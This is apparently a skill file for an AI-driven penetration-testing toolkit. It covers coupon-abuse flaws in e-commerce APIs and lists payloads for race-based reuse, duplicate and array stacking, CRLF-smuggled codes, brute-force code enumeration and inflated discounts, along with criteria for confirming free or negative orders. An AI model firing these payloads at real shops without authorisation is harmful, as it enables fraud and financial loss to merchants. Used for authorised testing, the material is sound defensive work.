---
skill: coupon-abuse
name: Coupon Abuse (Consolidator)
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-840, CWE-799]
tags: [vapt, logic, coupon, consolidator]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents]
inputs: [target, endpoints, coupon_endpoints]
outputs: [findings.json, evidence/]
---
# Coupon Abuse (Consolidator)

## Purpose
Consolidator — **load `99` first** for full payload catalogue; **`98`**
for race-based reuse.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary** (Phase 3 — coupon abuse)
- **`98-race-conditions`** — coupon reuse via race
- `52-horizontal-privilege-escalation` — coupon IDOR

## Top payloads (subset of 99)
```
POST /coupon/apply {"code": "SAVE10"}       ×20 parallel  (race)
{"coupon": "SAVE10", "coupon": "SAVE20"}     (stacking)
{"coupon": ["SAVE10", "SAVE20"]}             (array stacking)
{"coupon": "SAVE10;"}                        (semicolon)
{"coupon": "SAVE10%0d%0aSAVE20"}             (CRLF)
{"coupon": "save10"}                          (case)
{"coupon": "SAVE100"}                         (brute force)
{"coupon": "%"}                               (percent)
{"coupon": "100% off"}                        (free)
{"discount": 999999}
```

**Attack vectors**
- **Reuse** — apply same coupon to multiple orders (or via race).
- **Stacking** — apply multiple coupons (JSON array / duplicates / race).
- **Brute force** — enumerate coupon codes.
- **IDOR** — apply another user's coupon.
- **Expiration bypass** — apply expired coupon.
- **Category bypass** — apply product-specific coupon to wrong product.
- **Amount bypass** — coupon > cart total → negative order.
- **Case / whitespace** — `SAVE10` vs `save10` vs `SAVE10 `.

## Confirmed when
- Coupon reused → confirmed
- Coupons stacked → confirmed
- Coupon > cart total → free / negative order

## Card
```markdown
---
skill: coupon-abuse
card: true
full: full/142-coupon-abuse.md
severity: high
---
# Coupon Abuse — Card

## Purpose
Reuse, stacking, brute force, IDOR. Cross-ref `99` + `98`.

## Load when
- Coupon / promo / discount code endpoint

## Top payloads
| Attack | Payload |
|---|---|
| Reuse | POST coupon ×20 parallel |
| Stacking (JSON) | `{"coupon": ["A","B"]}` |
| Stacking (dup) | `{"coupon":"A","coupon":"B"}` |
| CRLF | `{"coupon":"A%0d%0aB"}` |
| Percent | `{"coupon":"%"}` |
| Free | `{"coupon":"100% off"}` |
| Brute force | enumerate `SAVE1`..`SAVE9999` |

## Confirmed when
- Coupon reused / stacked / applied twice
- Free or negative order via coupon

## Cross-refs
- **99 business logic** (primary) · **98 race**
- 52 IDOR (coupon IDOR)
```